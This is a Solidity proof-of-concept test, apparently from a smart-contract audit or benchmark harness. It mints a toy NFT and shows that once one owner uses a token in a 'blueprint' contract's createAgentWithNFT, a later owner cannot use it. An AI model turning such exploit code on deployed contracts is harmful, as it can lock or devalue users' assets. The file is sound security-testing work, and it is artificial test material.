// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract SimpleNFT_434_L00_r1 {
    mapping(uint256 => address) private _owners;

    function mint(address to, uint256 tokenId) external {
        _owners[tokenId] = to;
    }

    function ownerOf(uint256 tokenId) public view returns (address) {
        return _owners[tokenId];
    }

    function transferFrom(address from, address to, uint256 tokenId) external {
        require(_owners[tokenId] == from, "not owner");
        require(msg.sender == from, "not authorized");
        _owners[tokenId] = to;
    }
}

contract Exploit_434_L00_r1 is ExhibitHarness {
    SimpleNFT_434_L00_r1 nft;
    address constant ALICE = address(0xA11CE1);
    address constant BOB = address(0xB0B);
    address constant CAROL = address(0xCA401);

    function exploit() internal override {
        _impact("token_decimals", 18);

        nft = new SimpleNFT_434_L00_r1();
        blueprint.setNFTContractAddress(address(nft));

        nft.mint(CAROL, 1);
        nft.mint(ALICE, 123);

        // Before probe: Carol uses a fresh NFT successfully.
        bool okBefore = _tryCreate(CAROL, bytes32(uint256(1)), 1);
        assertTrue(okBefore, "before probe failed");

        // Alice uses NFT 123, locking its status to Pickup.
        bool aliceOk = _tryCreate(ALICE, bytes32(uint256(2)), 123);
        assertTrue(aliceOk, "alice create failed");

        // Alice transfers NFT 123 to Bob.
        vm.prank(ALICE);
        nft.transferFrom(ALICE, BOB, 123);

        // After probe: Bob, the new owner, cannot use NFT 123.
        bool okAfter = _tryCreate(BOB, bytes32(uint256(3)), 123);
        assertFalse(okAfter, "after probe should revert");
    }

    function _tryCreate(address user, bytes32 pid, uint256 tokenId) internal returns (bool ok) {
        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            "proposal",
            address(0),
            "https://server",
            tokenId
        );
        vm.prank(user);
        ok = _probe("createAgentWithNFT", address(blueprint), data);
    }
}
